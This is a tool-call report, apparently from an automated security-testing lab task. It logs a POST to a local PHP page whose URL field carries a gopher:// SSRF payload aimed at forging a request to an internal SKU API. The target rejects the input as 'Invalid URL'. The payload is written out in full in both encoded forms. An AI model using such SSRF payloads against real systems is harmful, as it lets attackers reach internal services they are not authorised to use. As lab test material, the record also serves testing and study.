# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: ssrf_gopher_sku_process_post
- **Call ID**: 3EygXXOO1mi1My0C7pGfpOICqSO

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=gopher%3A%2F%2F127.0.0.1%3A4455%2F_POST%2520%2Fsku_process%2520HTTP%2F1.1%250AHost%3A%20127.0.0.1%3A4455%250AContent-Type%3A%20application%2Fx-www-form-urlencoded%250AContent-Length%3A%2037%250A%250Asku%3Dtest123%26name%3Dtest%26description%3Dtest
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (556 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 305
Content-Type: application/x-www-form-urlencoded

url=gopher%253A%252F%252F127.0.0.1%253A4455%252F_POST%252520%252Fsku_process%252520HTTP%252F1.1%25250AHost%253A%2520127.0.0.1%253A4455%25250AContent-Type%253A%2520application%252Fx-www-form-urlencoded%25250AContent-Length%253A%252037%25250A%25250Asku%253Dtest123%2526name%253Dtest%2526description%253Dtest
[info] remote 127.0.0.1:8081 is open
[info] dns: 296ns, connect: 455.595µs, server: 26.38633ms, total: 27.36299ms
[info] response: HTTP/1.1 200 OK (body size: 792)
[info] request packet [size:556] saved to /home/djx/yakit-projects/temp/http-request-2808411176.txt
[info] response packet [size:990] saved to /home/djx/yakit-projects/temp/http-response-1824205999.txt
[info] response packet (990 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 05:37:43 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 792

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="gopher%3A%2F%2F127.0.0.1%3A4455%2F_POST%2520%2Fsku_process%2520HTTP%2F1.1%250AHost%3A%20127.0.0.1%3A4455%250AContent-Type%3A%20application%2Fx-www-form-urlencoded%250AContent-Length%3A%2037%250A%250Asku%3Dtest123%26name%3Dtest%26description%3Dtest" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
